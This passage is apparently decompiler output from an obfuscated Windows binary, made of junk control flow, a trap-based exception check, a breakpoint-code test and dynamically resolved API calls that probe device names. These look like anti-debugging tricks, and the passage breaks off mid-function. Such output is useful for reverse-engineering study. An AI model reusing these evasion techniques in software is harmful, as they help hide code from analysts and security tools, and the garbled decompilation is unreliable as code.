// WARNING: Removing unreachable block (ram,0x00422358)
// WARNING: Removing unreachable block (ram,0x00421c60)
// WARNING: Removing unreachable block (ram,0x00421fc0)
// WARNING: Removing unreachable block (ram,0x00421c5d)
// WARNING: Removing unreachable block (ram,0x00421cde)
// WARNING: Removing unreachable block (ram,0x00422106)
// WARNING: Heritage AFTER dead removal. Example location: s0xffffff60 : 0x0042225a
// WARNING: Removing unreachable block (ram,0x0042212e)
// WARNING: Removing unreachable block (ram,0x00422129)
// WARNING: Removing unreachable block (ram,0x0042210c)
// WARNING: Removing unreachable block (ram,0x00421ff9)
// WARNING: Removing unreachable block (ram,0x00421fc6)
// WARNING: Removing unreachable block (ram,0x00421d3b)
// WARNING: Removing unreachable block (ram,0x00421c85)
// WARNING: Removing unreachable block (ram,0x00421caf)
// WARNING: Removing unreachable block (ram,0x00421e7b)
// WARNING: Removing unreachable block (ram,0x00421f57)
// WARNING: Removing unreachable block (ram,0x0042215e)
// WARNING: Removing unreachable block (ram,0x00422183)
// WARNING: Removing unreachable block (ram,0x00422021)
// WARNING: Removing unreachable block (ram,0x0042201e)
// WARNING: Removing unreachable block (ram,0x00421ea0)
// WARNING: Removing unreachable block (ram,0x00421d60)
// WARNING: Removing unreachable block (ram,0x00421cd4)
// WARNING: Removing unreachable block (ram,0x00421cd7)
// WARNING: Removing unreachable block (ram,0x00421d63)
// WARNING: Removing unreachable block (ram,0x00421ea3)
// WARNING: Removing unreachable block (ram,0x00422134)
// WARNING: Removing unreachable block (ram,0x00422186)
// WARNING: Removing unreachable block (ram,0x00421d97)
// WARNING: Removing unreachable block (ram,0x00421d92)
// WARNING: Removing unreachable block (ram,0x00421ce3)
// WARNING: Removing unreachable block (ram,0x00421eea)
// WARNING: Removing unreachable block (ram,0x00421d9d)
// WARNING: Removing unreachable block (ram,0x00421ce9)
// WARNING: Removing unreachable block (ram,0x00421ef0)
// WARNING: Removing unreachable block (ram,0x00421dc5)
// WARNING: Removing unreachable block (ram,0x00421d11)
// WARNING: Removing unreachable block (ram,0x00421def)
// WARNING: Removing unreachable block (ram,0x00421e14)
// WARNING: Removing unreachable block (ram,0x00421e17)
// WARNING: Removing unreachable block (ram,0x00421e23)
// WARNING: Removing unreachable block (ram,0x00421e1e)
// WARNING: Removing unreachable block (ram,0x00421e29)
// WARNING: Removing unreachable block (ram,0x00421e51)
// WARNING: Restarted to delay deadcode elimination for space: stack

undefined2 __fastcall FUN_00421c0d(uint param_1,undefined4 param_2)

{
  byte *pbVar1;
  uint uVar2;
  code *pcVar3;
  int *piVar4;
  int extraout_ECX;
  byte bVar5;
  int extraout_EDX;
  bool bVar6;
  bool bVar7;
  undefined1 uVar8;
  uint *in_stack_00000004;
  short local_a0;
  _OSVERSIONINFOA local_9c;
  undefined2 local_8;
  
  local_9c.dwOSVersionInfoSize = 0x94;
  piVar4 = (int *)GetVersionExA(&local_9c);
  bVar6 = false;
  if (piVar4 != (int *)0x0) {
    while (bVar7 = false, bVar6) {
      *piVar4 = *piVar4 + (int)piVar4;
      pbVar1 = (byte *)(extraout_EDX + 1);
      bVar5 = (byte)((uint)extraout_EDX >> 8);
      bVar6 = CARRY1(*pbVar1,bVar5);
      *pbVar1 = *pbVar1 + bVar5;
    }
    while (!bVar7) {
      bVar7 = true;
    }
    bVar6 = local_9c.dwPlatformId < 2;
    if (local_9c.dwPlatformId == 2) {
      bVar6 = true;
    }
  }
  DAT_0042d5f0 = 0xff;
  FUN_0042237a(extraout_ECX,extraout_EDX);
  if (bVar6) goto LAB_00422064_1;
  bVar6 = false;
  while (!bVar6) {
LAB_00422064_1:
    bVar6 = true;
  }
  if (bVar6) goto LAB_0042208c_1;
  bVar6 = false;
  while (!bVar6) {
LAB_0042208c_1:
    bVar6 = true;
  }
  local_8 = 0;
  if (DAT_0042d5f0 != -0x3ffffffb) {
    uVar2 = *in_stack_00000004;
    *in_stack_00000004 = uVar2 + 0xf71;
    if (0xfffff08e < uVar2) goto LAB_004221ca_1;
    bVar6 = false;
    while (!bVar6) {
LAB_004221ca_1:
      bVar6 = true;
    }
    if (bVar6) goto LAB_004221f2_1;
    uVar8 = false;
    while (!(bool)uVar8) {
LAB_004221f2_1:
      uVar8 = true;
    }
    local_8 = 1;
    if (!(bool)uVar8) {
      uVar8 = true;
    }
    if (!(bool)uVar8) {
      pcVar3 = (code *)swi(0x20);
      (*pcVar3)();
    }
    if (!(bool)uVar8) {
      uVar8 = true;
    }
    if (!(bool)uVar8) {
      pcVar3 = (code *)swi(0x20);
      (*pcVar3)();
    }
  }
  uVar8 = false;
  if (local_a0 != 0) {
    uVar2 = *in_stack_00000004;
    *in_stack_00000004 = uVar2 + 0x37a;
    local_8 = 1;
    if (0xfffffc85 < uVar2) goto LAB_00422281_1;
    bVar6 = false;
    while (!bVar6) {
LAB_00422281_1:
      bVar6 = true;
    }
    if (bVar6) goto LAB_004222a9_1;
    uVar8 = false;
    while (!(bool)uVar8) {
LAB_004222a9_1:
      uVar8 = true;
    }
  }
  if (!(bool)uVar8) {
    uVar8 = true;
  }
  if (!(bool)uVar8) {
    pcVar3 = (code *)swi(0x20);
    (*pcVar3)();
  }
  if (!(bool)uVar8) {
    uVar8 = true;
  }
  if (!(bool)uVar8) {
    pcVar3 = (code *)swi(0x20);
    (*pcVar3)();
  }
  if ((bool)uVar8) goto LAB_00422335_1;
  bVar6 = false;
  while (!bVar6) {
LAB_00422335_1:
    bVar6 = true;
  }
  if (bVar6) goto LAB_0042235d_1;
  bVar6 = false;
  while (!bVar6) {
LAB_0042235d_1:
    bVar6 = true;
  }
  return local_8;
}



// WARNING: Instruction at (ram,0x0042292a) overlaps instruction at (ram,0x00422929)
// 
// WARNING: Control flow encountered bad instruction data
// WARNING: Removing unreachable block (ram,0x004223c5)
// WARNING: Removing unreachable block (ram,0x00422878)
// WARNING: Removing unreachable block (ram,0x0042292c)
// WARNING: Removing unreachable block (ram,0x00422904)
// WARNING: Removing unreachable block (ram,0x004228a0)
// WARNING: Removing unreachable block (ram,0x004227ec)
// WARNING: Removing unreachable block (ram,0x004227c4)
// WARNING: Removing unreachable block (ram,0x004227ca)
// WARNING: Removing unreachable block (ram,0x00422738)
// WARNING: Removing unreachable block (ram,0x0042269c)
// WARNING: Removing unreachable block (ram,0x00422674)
// WARNING: Removing unreachable block (ram,0x00422610)
// WARNING: Removing unreachable block (ram,0x004225e8)
// WARNING: Removing unreachable block (ram,0x0042255c)
// WARNING: Removing unreachable block (ram,0x00422534)
// WARNING: Removing unreachable block (ram,0x004224d0)
// WARNING: Removing unreachable block (ram,0x0042242a)
// WARNING: Removing unreachable block (ram,0x00422402)
// WARNING: Removing unreachable block (ram,0x0042240a)
// WARNING: Removing unreachable block (ram,0x004223d7)
// WARNING: Removing unreachable block (ram,0x004223ea)
// WARNING: Removing unreachable block (ram,0x004223f4)
// WARNING: Removing unreachable block (ram,0x0042241c)
// WARNING: Removing unreachable block (ram,0x004224b6)
// WARNING: Removing unreachable block (ram,0x004224be)
// WARNING: Removing unreachable block (ram,0x0042248b)
// WARNING: Removing unreachable block (ram,0x004224de)
// WARNING: Removing unreachable block (ram,0x00422542)
// WARNING: Removing unreachable block (ram,0x0042256a)
// WARNING: Removing unreachable block (ram,0x004225f6)
// WARNING: Removing unreachable block (ram,0x0042261e)
// WARNING: Removing unreachable block (ram,0x00422682)
// WARNING: Removing unreachable block (ram,0x004226aa)
// WARNING: Removing unreachable block (ram,0x00422752)
// WARNING: Removing unreachable block (ram,0x004227de)
// WARNING: Removing unreachable block (ram,0x0042286a)
// WARNING: Removing unreachable block (ram,0x00422892)
// WARNING: Removing unreachable block (ram,0x004228f6)
// WARNING: Removing unreachable block (ram,0x0042291e)
// WARNING: Removing unreachable block (ram,0x00422760)
// WARNING: Removing unreachable block (ram,0x004224a8)
// WARNING: Removing unreachable block (ram,0x004223ed)
// WARNING: Removing unreachable block (ram,0x00422787)
// WARNING: Heritage AFTER dead removal. Example location: s0xffffffec : 0x00422b9c
// WARNING: Removing unreachable block (ram,0x00422813)
// WARNING: Removing unreachable block (ram,0x004227ac)
// WARNING: Removing unreachable block (ram,0x00422591)
// WARNING: Removing unreachable block (ram,0x00422451)
// WARNING: Removing unreachable block (ram,0x004223f9)
// WARNING: Removing unreachable block (ram,0x00422505)
// WARNING: Removing unreachable block (ram,0x00422645)
// WARNING: Removing unreachable block (ram,0x004227af)
// WARNING: Removing unreachable block (ram,0x004228c7)
// WARNING: Removing unreachable block (ram,0x004227bb)
// WARNING: Removing unreachable block (ram,0x004227b6)
// WARNING: Removing unreachable block (ram,0x004228ec)
// WARNING: Removing unreachable block (ram,0x00422838)
// WARNING: Removing unreachable block (ram,0x004225b9)
// WARNING: Removing unreachable block (ram,0x0042252d)
// WARNING: Removing unreachable block (ram,0x00422479)
// WARNING: Removing unreachable block (ram,0x004223ff)
// WARNING: Removing unreachable block (ram,0x00422476)
// WARNING: Removing unreachable block (ram,0x0042252a)
// WARNING: Removing unreachable block (ram,0x004225b6)
// WARNING: Removing unreachable block (ram,0x0042266a)
// WARNING: Removing unreachable block (ram,0x0042266d)
// WARNING: Removing unreachable block (ram,0x0042283b)
// WARNING: Removing unreachable block (ram,0x004228ef)
// WARNING: Removing unreachable block (ram,0x0042286f)
// WARNING: Removing unreachable block (ram,0x00422679)
// WARNING: Removing unreachable block (ram,0x004225ed)
// WARNING: Removing unreachable block (ram,0x004224ad)
// WARNING: Removing unreachable block (ram,0x00422427)
// WARNING: Removing unreachable block (ram,0x00422539)
// WARNING: Removing unreachable block (ram,0x004227c1)
// WARNING: Removing unreachable block (ram,0x004228fb)
// WARNING: Removing unreachable block (ram,0x00422901)
// WARNING: Removing unreachable block (ram,0x004224b3)
// WARNING: Removing unreachable block (ram,0x0042253f)
// WARNING: Removing unreachable block (ram,0x004225f3)
// WARNING: Removing unreachable block (ram,0x0042267f)
// WARNING: Removing unreachable block (ram,0x004227e9)
// WARNING: Removing unreachable block (ram,0x00422875)
// WARNING: Removing unreachable block (ram,0x00422923)
// WARNING: Removing unreachable block (ram,0x0042289d)
// WARNING: Removing unreachable block (ram,0x004226a7)
// WARNING: Removing unreachable block (ram,0x0042261b)
// WARNING: Removing unreachable block (ram,0x00422567)
// WARNING: Removing unreachable block (ram,0x004224db)
// WARNING: Removing unreachable block (ram,0x00422929)
// WARNING: Restarted to delay deadcode elimination for space: stack

uint * __fastcall FUN_0042237a(int param_1,undefined4 param_2)

{
  byte bVar1;
  code *pcVar2;
  uint *puVar3;
  undefined1 uVar4;
  bool bVar5;
  bool bVar6;
  void *local_14;
  undefined1 *puStack_10;
  undefined *puStack_c;
  undefined4 local_8;
  
  local_8 = 0;
  puStack_c = &DAT_004261c0;
  puStack_10 = &LAB_004118a0;
  local_14 = ExceptionList;
  uVar4 = true;
  pcVar2 = (code *)swi(1);
  ExceptionList = &local_14;
  puVar3 = (uint *)(*pcVar2)();
  if (!(bool)uVar4) {
    uVar4 = true;
  }
  if (!(bool)uVar4) {
    pcVar2 = (code *)swi(0x20);
    puVar3 = (uint *)(*pcVar2)();
  }
  if (!(bool)uVar4) {
    uVar4 = true;
  }
  if (!(bool)uVar4) {
    pcVar2 = (code *)swi(0x20);
    puVar3 = (uint *)(*pcVar2)();
  }
  bVar6 = false;
  if ((bool)uVar4) goto LAB_0042272f_1;
  while (bVar5 = false, bVar6) {
    bVar1 = (byte)*puVar3 + (byte)puVar3;
    bVar6 = CARRY1((byte)*puVar3,(byte)puVar3) || 0xfe < bVar1;
    *(byte *)puVar3 = bVar1 + 1;
  }
  while (!bVar5) {
LAB_0042272f_1:
    bVar5 = true;
  }
  if (bVar5) goto LAB_00422757_1;
  puVar3 = (uint *)&DAT_90870972;
  bVar6 = false;
  while (!bVar6) {
LAB_00422757_1:
    bVar6 = true;
  }
  if (!bVar6) {
    puVar3 = (uint *)&DAT_90870972;
  }
  ExceptionList = local_14;
  return puVar3;
}



// WARNING: Instruction at (ram,0x00423065) overlaps instruction at (ram,0x00423064)
// 
// WARNING: Control flow encountered bad instruction data
// WARNING: Removing unreachable block (ram,0x00423067)
// WARNING: Removing unreachable block (ram,0x0042303f)
// WARNING: Removing unreachable block (ram,0x00422fa5)
// WARNING: Removing unreachable block (ram,0x00422f7d)
// WARNING: Removing unreachable block (ram,0x00422f19)
// WARNING: Removing unreachable block (ram,0x00422ef1)
// WARNING: Removing unreachable block (ram,0x00422e58)
// WARNING: Removing unreachable block (ram,0x00422e30)
// WARNING: Removing unreachable block (ram,0x00422dcc)
// WARNING: Removing unreachable block (ram,0x00422da4)
// WARNING: Removing unreachable block (ram,0x00422d18)
// WARNING: Removing unreachable block (ram,0x00422c9a)
// WARNING: Removing unreachable block (ram,0x00422c72)
// WARNING: Removing unreachable block (ram,0x00422bd8)
// WARNING: Removing unreachable block (ram,0x00422bbe)
// WARNING: Removing unreachable block (ram,0x00422be6)
// WARNING: Removing unreachable block (ram,0x00422c8c)
// WARNING: Removing unreachable block (ram,0x00422cfe)
// WARNING: Removing unreachable block (ram,0x00422d26)
// WARNING: Removing unreachable block (ram,0x00422dda)
// WARNING: Removing unreachable block (ram,0x00422e3e)
// WARNING: Removing unreachable block (ram,0x00422eff)
// WARNING: Removing unreachable block (ram,0x00422f27)
// WARNING: Removing unreachable block (ram,0x00422f8b)
// WARNING: Removing unreachable block (ram,0x00422fb3)
// WARNING: Removing unreachable block (ram,0x00423059)
// WARNING: Removing unreachable block (ram,0x00422e66)
// WARNING: Removing unreachable block (ram,0x00422db2)
// WARNING: Removing unreachable block (ram,0x00422cf0)
// WARNING: Removing unreachable block (ram,0x00422e8d)
// WARNING: Removing unreachable block (ram,0x00423031)
// WARNING: Removing unreachable block (ram,0x00422fda)
// WARNING: Removing unreachable block (ram,0x00422eb5)
// WARNING: Removing unreachable block (ram,0x00422e01)
// WARNING: Removing unreachable block (ram,0x00422cc1)
// WARNING: Removing unreachable block (ram,0x00422c0d)
// WARNING: Removing unreachable block (ram,0x00422d4d)
// WARNING: Removing unreachable block (ram,0x00422eb2)
// WARNING: Removing unreachable block (ram,0x00422f4e)
// WARNING: Removing unreachable block (ram,0x0042308e)
// WARNING: Removing unreachable block (ram,0x004230b3)
// WARNING: Removing unreachable block (ram,0x00422fff)
// WARNING: Removing unreachable block (ram,0x00422f73)
// WARNING: Removing unreachable block (ram,0x00422e29)
// WARNING: Removing unreachable block (ram,0x00422d75)
// WARNING: Removing unreachable block (ram,0x00422ce9)
// WARNING: Removing unreachable block (ram,0x00422c35)
// WARNING: Removing unreachable block (ram,0x00422c32)
// WARNING: Removing unreachable block (ram,0x00422ce6)
// WARNING: Removing unreachable block (ram,0x00422d72)
// WARNING: Removing unreachable block (ram,0x00422e26)
// WARNING: Removing unreachable block (ram,0x00422ef6)
// WARNING: Removing unreachable block (ram,0x00422f76)
// WARNING: Removing unreachable block (ram,0x00423002)
// WARNING: Removing unreachable block (ram,0x004230b6)
// WARNING: Removing unreachable block (ram,0x00422c69)
// WARNING: Removing unreachable block (ram,0x00422c64)
// WARNING: Removing unreachable block (ram,0x00422f82)
// WARNING: Removing unreachable block (ram,0x00422e35)
// WARNING: Removing unreachable block (ram,0x00422da9)
// WARNING: Removing unreachable block (ram,0x00422cf5)
// WARNING: Removing unreachable block (ram,0x00422efc)
// WARNING: Removing unreachable block (ram,0x00423036)
// WARNING: Removing unreachable block (ram,0x00422f88)
// WARNING: Removing unreachable block (ram,0x00422f24)
// WARNING: Removing unreachable block (ram,0x00422e3b)
// WARNING: Removing unreachable block (ram,0x00422daf)
// WARNING: Removing unreachable block (ram,0x00422cfb)
// WARNING: Removing unreachable block (ram,0x00422c6f)
// WARNING: Removing unreachable block (ram,0x0042303c)
// WARNING: Removing unreachable block (ram,0x00422fb0)
// WARNING: Removing unreachable block (ram,0x00422e63)
// WARNING: Removing unreachable block (ram,0x00422dd7)
// WARNING: Removing unreachable block (ram,0x00422d23)
// WARNING: Removing unreachable block (ram,0x00422c97)
// WARNING: Removing unreachable block (ram,0x00423064)

undefined4 __fastcall FUN_00422bad(uint param_1,int param_2)

{
  bool in_CF;
  bool bVar1;
  undefined4 *in_stack_00000004;
  
  if (in_CF) goto LAB_00422bb5_1;
  bVar1 = false;
  while (!bVar1) {
LAB_00422bb5_1:
    bVar1 = true;
  }
  if (bVar1) goto LAB_00422bdd_1;
  bVar1 = false;
  while (!bVar1) {
LAB_00422bdd_1:
    bVar1 = true;
  }
  DAT_0042d5f0 = *(undefined4 *)*in_stack_00000004;
  return 1;
}



// WARNING: Instruction at (ram,0x00423447) overlaps instruction at (ram,0x00423446)
// 
// WARNING: Control flow encountered bad instruction data
// WARNING: Removing unreachable block (ram,0x00423379)
// WARNING: Removing unreachable block (ram,0x00423385)
// WARNING: Removing unreachable block (ram,0x00423380)
// WARNING: Removing unreachable block (ram,0x00423449)
// WARNING: Removing unreachable block (ram,0x00423321)
// WARNING: Removing unreachable block (ram,0x00423329)
// WARNING: Removing unreachable block (ram,0x004232f9)
// WARNING: Removing unreachable block (ram,0x004231ca)
// WARNING: Removing unreachable block (ram,0x00423195)
// WARNING: Removing unreachable block (ram,0x004230fe)
// WARNING: Removing unreachable block (ram,0x004230e4)
// WARNING: Removing unreachable block (ram,0x0042310c)
// WARNING: Removing unreachable block (ram,0x004231bc)
// WARNING: Removing unreachable block (ram,0x0042322e)
// WARNING: Removing unreachable block (ram,0x004233b6)
// WARNING: Removing unreachable block (ram,0x00423263)
// WARNING: Removing unreachable block (ram,0x00423313)
// WARNING: Removing unreachable block (ram,0x00423314)
// WARNING: Removing unreachable block (ram,0x0042343b)
// WARNING: Removing unreachable block (ram,0x004231a2)
// WARNING: Removing unreachable block (ram,0x0042338b)
// WARNING: Removing unreachable block (ram,0x00423220)
// WARNING: Removing unreachable block (ram,0x0042338e)
// WARNING: Removing unreachable block (ram,0x004233a8)
// WARNING: Removing unreachable block (ram,0x004233ad)
// WARNING: Removing unreachable block (ram,0x00423133)
// WARNING: Removing unreachable block (ram,0x004231f1)
// WARNING: Removing unreachable block (ram,0x0042328a)
// WARNING: Removing unreachable block (ram,0x004232af)
// WARNING: Removing unreachable block (ram,0x00423216)
// WARNING: Removing unreachable block (ram,0x00423162)
// WARNING: Removing unreachable block (ram,0x00423165)
// WARNING: Removing unreachable block (ram,0x00423219)
// WARNING: Removing unreachable block (ram,0x004233b3)
// WARNING: Removing unreachable block (ram,0x004232b2)
// WARNING: Removing unreachable block (ram,0x004232f0)
// WARNING: Removing unreachable block (ram,0x004232eb)
// WARNING: Removing unreachable block (ram,0x00423199)
// WARNING: Removing unreachable block (ram,0x00423225)
// WARNING: Removing unreachable block (ram,0x00423255)
// WARNING: Removing unreachable block (ram,0x0042322b)
// WARNING: Removing unreachable block (ram,0x0042319f)
// WARNING: Removing unreachable block (ram,0x004232f6)
// WARNING: Removing unreachable block (ram,0x0042331e)
// WARNING: Removing unreachable block (ram,0x004231c7)
// WARNING: Removing unreachable block (ram,0x00423348)
// WARNING: Removing unreachable block (ram,0x004233e1)
// WARNING: Removing unreachable block (ram,0x004233e4)
// WARNING: Removing unreachable block (ram,0x00423409)
// WARNING: Removing unreachable block (ram,0x0042340c)
// WARNING: Removing unreachable block (ram,0x00423440)
// WARNING: Removing unreachable block (ram,0x00423446)

undefined4 __fastcall FUN_004230d0(undefined4 param_1,undefined4 param_2,undefined4 *param_3)

{
  bool bVar1;
  undefined4 uVar2;
  
  if (&stack0xfffffffc < (undefined1 *)0x8) goto LAB_004230db_1;
  bVar1 = false;
  while (!bVar1) {
LAB_004230db_1:
    bVar1 = true;
  }
  if (bVar1) goto LAB_00423103_1;
  bVar1 = false;
  while (!bVar1) {
LAB_00423103_1:
    bVar1 = true;
  }
  if (*(int *)*param_3 == -0x7ffffffd) {
    bVar1 = false;
    while (!bVar1) {
      bVar1 = true;
    }
    DAT_0042d5f4 = 1;
    uVar2 = 0xffffffff;
  }
  else {
    uVar2 = 0;
  }
  return uVar2;
}



// WARNING: Instruction at (ram,0x00423e7b) overlaps instruction at (ram,0x00423e7a)
// 
// WARNING: Control flow encountered bad instruction data
// WARNING (jumptable): Unable to track spacebase fully for stack
// WARNING: Removing unreachable block (ram,0x00423cf8)
// WARNING: Removing unreachable block (ram,0x0042392a)
// WARNING: Removing unreachable block (ram,0x0042372e)
// WARNING: Removing unreachable block (ram,0x00423668)
// WARNING: Removing unreachable block (ram,0x00423c32)
// WARNING: Removing unreachable block (ram,0x00423d00)
// WARNING: Removing unreachable block (ram,0x00423c66)
// WARNING: Removing unreachable block (ram,0x00423c61)
// WARNING: Removing unreachable block (ram,0x00423d0c)
// WARNING: Removing unreachable block (ram,0x00423d07)
// WARNING: Removing unreachable block (ram,0x00423e7d)
// WARNING: Removing unreachable block (ram,0x00423e55)
// WARNING: Removing unreachable block (ram,0x00423e5b)
// WARNING: Removing unreachable block (ram,0x00423de3)
// WARNING: Removing unreachable block (ram,0x00423d3d)
// WARNING: Removing unreachable block (ram,0x00423d15)
// WARNING: Removing unreachable block (ram,0x00423ca1)
// WARNING: Removing unreachable block (ram,0x00423c6f)
// WARNING: Removing unreachable block (ram,0x00423bd6)
// WARNING: Removing unreachable block (ram,0x00423b8b)
// WARNING: Removing unreachable block (ram,0x00423b1d)
// WARNING: Removing unreachable block (ram,0x00423a60)
// WARNING: Removing unreachable block (ram,0x00423a38)
// WARNING: Removing unreachable block (ram,0x00423a40)
// WARNING: Removing unreachable block (ram,0x00423a0d)
// WARNING: Removing unreachable block (ram,0x004239a6)
// WARNING: Removing unreachable block (ram,0x0042397e)
// WARNING: Removing unreachable block (ram,0x0042386f)
// WARNING: Removing unreachable block (ram,0x004237ce)
// WARNING: Removing unreachable block (ram,0x00423782)
// WARNING: Removing unreachable block (ram,0x0042367d)
// WARNING: Removing unreachable block (ram,0x00423674)
// WARNING: Removing unreachable block (ram,0x004235c5)
// WARNING: Removing unreachable block (ram,0x0042359d)
// WARNING: Removing unreachable block (ram,0x00423511)
// WARNING: Removing unreachable block (ram,0x004234e9)
// WARNING: Removing unreachable block (ram,0x00423485)
// WARNING: Removing unreachable block (ram,0x00423493)
// WARNING: Removing unreachable block (ram,0x004234f7)
// WARNING: Removing unreachable block (ram,0x0042351f)
// WARNING: Removing unreachable block (ram,0x004235ab)
// WARNING: Removing unreachable block (ram,0x004235d3)
// WARNING: Removing unreachable block (ram,0x0042366f)
// WARNING: Removing unreachable block (ram,0x004236a5)
// WARNING: Removing unreachable block (ram,0x00423790)
// WARNING: Removing unreachable block (ram,0x00423861)
// WARNING: Removing unreachable block (ram,0x004238ad)
// WARNING: Removing unreachable block (ram,0x0042398c)
// WARNING: Removing unreachable block (ram,0x00423a2a)
// WARNING: Removing unreachable block (ram,0x00423a52)
// WARNING: Removing unreachable block (ram,0x00423af9)
// WARNING: Removing unreachable block (ram,0x00423b01)
// WARNING: Removing unreachable block (ram,0x00423ace)
// WARNING: Removing unreachable block (ram,0x00423b2b)
// WARNING: Removing unreachable block (ram,0x00423b99)
// WARNING: Removing unreachable block (ram,0x00423c6c)
// WARNING: Removing unreachable block (ram,0x00423c93)
// WARNING: Removing unreachable block (ram,0x00423d12)
// WARNING: Removing unreachable block (ram,0x00423d2f)
// WARNING: Removing unreachable block (ram,0x00423dc9)
// WARNING: Removing unreachable block (ram,0x00423e6f)
// WARNING: Removing unreachable block (ram,0x00423df1)
// WARNING: Removing unreachable block (ram,0x004239b4)
// WARNING: Removing unreachable block (ram,0x0042369c)
// WARNING: Removing unreachable block (ram,0x00423697)
// WARNING: Removing unreachable block (ram,0x00423d34)
// WARNING: Removing unreachable block (ram,0x00423aeb)
// WARNING: Removing unreachable block (ram,0x0042367a)
// WARNING: Removing unreachable block (ram,0x00423c98)
// WARNING: Removing unreachable block (ram,0x00423e18)
// WARNING: Heritage AFTER dead removal. Example location: s0xffffff48 : 0x004237ad
// WARNING: Removing unreachable block (ram,0x00423e40)
// WARNING: Removing unreachable block (ram,0x00423d64)
// WARNING: Removing unreachable block (ram,0x00423cc8)
// WARNING: Removing unreachable block (ram,0x00423c9e)
// WARNING: Removing unreachable block (ram,0x004237f5)
// WARNING: Removing unreachable block (ram,0x00423546)
// WARNING: Removing unreachable block (ram,0x004234ba)
// WARNING: Removing unreachable block (ram,0x004236a2)
// WARNING: Removing unreachable block (ram,0x00423a87)
// WARNING: Removing unreachable block (ram,0x00423bfd)
// WARNING: Removing unreachable block (ram,0x00423d3a)
// WARNING: Removing unreachable block (ram,0x00423e3d)
// WARNING: Removing unreachable block (ram,0x00423ea4)
// WARNING: Removing unreachable block (ram,0x00423e4c)
// WARNING: Removing unreachable block (ram,0x00423e47)
// WARNING: Removing unreachable block (ram,0x00423ec9)
// WARNING: Removing unreachable block (ram,0x00423aaf)
// WARNING: Removing unreachable block (ram,0x0042356e)
// WARNING: Removing unreachable block (ram,0x004234e2)
// WARNING: Removing unreachable block (ram,0x004234df)
// WARNING: Removing unreachable block (ram,0x0042356b)
// WARNING: Removing unreachable block (ram,0x00423aac)
// WARNING: Removing unreachable block (ram,0x00423d89)
// WARNING: Removing unreachable block (ram,0x00423d8c)
// WARNING: Removing unreachable block (ram,0x00423ecc)
// WARNING: Removing unreachable block (ram,0x00423dc0)
// WARNING: Removing unreachable block (ram,0x00423dbb)
// WARNING: Removing unreachable block (ram,0x004235a2)
// WARNING: Removing unreachable block (ram,0x004234ee)
// WARNING: Removing unreachable block (ram,0x00423e52)
// WARNING: Removing unreachable block (ram,0x00423dc6)
// WARNING: Removing unreachable block (ram,0x004235a8)
// WARNING: Removing unreachable block (ram,0x004234f4)
// WARNING: Removing unreachable block (ram,0x00423e7a)
// WARNING: Removing unreachable block (ram,0x004235d0)
// WARNING: Removing unreachable block (ram,0x0042351c)
// WARNING: Removing unreachable block (ram,0x00423dee)
// WARNING: Restarted to delay deadcode elimination for space: stack

uint __fastcall FUN_0042345e(uint param_1,undefined4 param_2)

{
  byte *pbVar1;
  code *pcVar2;
  LPCSTR pCVar3;
  HMODULE hModule;
  FARPROC pFVar4;
  undefined1 *puVar5;
  int *piVar6;
  byte bVar8;
  int extraout_EDX;
  int extraout_EDX_00;
  int iVar7;
  int extraout_EDX_01;
  bool bVar9;
  undefined1 uVar10;
  bool bVar11;
  uint *in_stack_00000004;
  HANDLE local_b8;
  _OSVERSIONINFOA local_98;
  
  if (&stack0xfffffffc < (undefined1 *)0xb4) goto LAB_0042348a_1;
  bVar9 = false;
  while (!bVar9) {
LAB_0042348a_1:
    bVar9 = true;
  }
  pCVar3 = FUN_0041b3c0(&DAT_004295e0);
  bVar9 = (undefined1 *)0xfffffffb < &stack0xffffff38;
  hModule = GetModuleHandleA(pCVar3);
  if (!bVar9) {
    bVar9 = true;
  }
  if (!bVar9) {
    pcVar2 = (code *)swi(0x20);
    (*pcVar2)();
  }
  uVar10 = false;
  if (hModule != (HMODULE)0x0) {
    pCVar3 = FUN_0041b3c0(&DAT_00429620);
    bVar9 = true;
    pFVar4 = GetProcAddress(hModule,pCVar3);
    if (!bVar9) {
      bVar9 = true;
    }
    if (!bVar9) {
      pcVar2 = (code *)swi(0x20);
      (*pcVar2)();
    }
    uVar10 = false;
    if (pFVar4 != (FARPROC)0x0) {
      puVar5 = FUN_0041b3c0(&DAT_004295f0);
      bVar9 = true;
      local_b8 = (HANDLE)(*pFVar4)(puVar5,0xc0000000,3,0,3,0x80);
      if (bVar9) goto LAB_00423787_1;
      bVar9 = false;
      while (!bVar9) {
LAB_00423787_1:
        bVar9 = true;
      }
      bVar9 = local_b8 != (HANDLE)0xffffffff;
      if (local_b8 == (HANDLE)0xffffffff) {
        puVar5 = FUN_0041b3c0(&DAT_00429600);
        uVar10 = (undefined1 *)0xfffffffb < &stack0xffffff38;
        local_b8 = (HANDLE)(*pFVar4)(puVar5,0xc0000000,3,0,3,0x80);
        if (!(bool)uVar10) {
          uVar10 = true;
        }
        if (!(bool)uVar10) {
          pcVar2 = (code *)swi(0x20);
          (*pcVar2)();
        }
        if ((bool)uVar10) goto LAB_00423866_1;
        bVar9 = false;
        while (!bVar9) {
LAB_00423866_1:
          bVar9 = true;
        }
        bVar9 = local_b8 != (HANDLE)0xffffffff;
        if (local_b8 != (HANDLE)0xffffffff) {
          CloseHandle(local_b8);
          bVar11 = false;
          iVar7 = extraout_EDX_00;
          if (bVar9) goto LAB_004238a4_1;
          while (bVar9 = false, bVar11) {
            pbVar1 = (byte *)(iVar7 + 2);
            bVar8 = (byte)((uint)(iVar7 + 1) >> 8);
            bVar11 = CARRY1(*pbVar1,bVar8);
            *pbVar1 = *pbVar1 + bVar8;
            iVar7 = iVar7 + 1;
          }
          while (!bVar9) {
LAB_004238a4_1:
            bVar9 = true;
          }
        }
      }
      else {
        CloseHandle(local_b8);
        bVar11 = false;
        iVar7 = extraout_EDX;
        if (bVar9) goto LAB_004237c5_1;
        while (bVar9 = false, bVar11) {
          pbVar1 = (byte *)(iVar7 + 2);
          bVar8 = (byte)((uint)(iVar7 + 1) >> 8);
          bVar11 = CARRY1(*pbVar1,bVar8);
          *pbVar1 = *pbVar1 + bVar8;
          iVar7 = iVar7 + 1;
        }
        while (!bVar9) {
LAB_004237c5_1:
          bVar9 = true;
        }
      }
      uVar10 = local_b8 != (HANDLE)0xffffffff;
      if (local_b8 == (HANDLE)0xffffffff) {
        puVar5 = FUN_0041b3c0(&DAT_00429610);
        bVar9 = true;
        local_b8 = (HANDLE)(*pFVar4)(puVar5,0xc0000000,3,0,3,0x80);
        if (bVar9) goto LAB_00423983_1;
        bVar9 = false;
        while (!bVar9) {
LAB_00423983_1:
          bVar9 = true;
        }
        if (bVar9) goto LAB_004239ab_1;
        bVar9 = false;
        while (!bVar9) {
LAB_004239ab_1:
          bVar9 = true;
        }
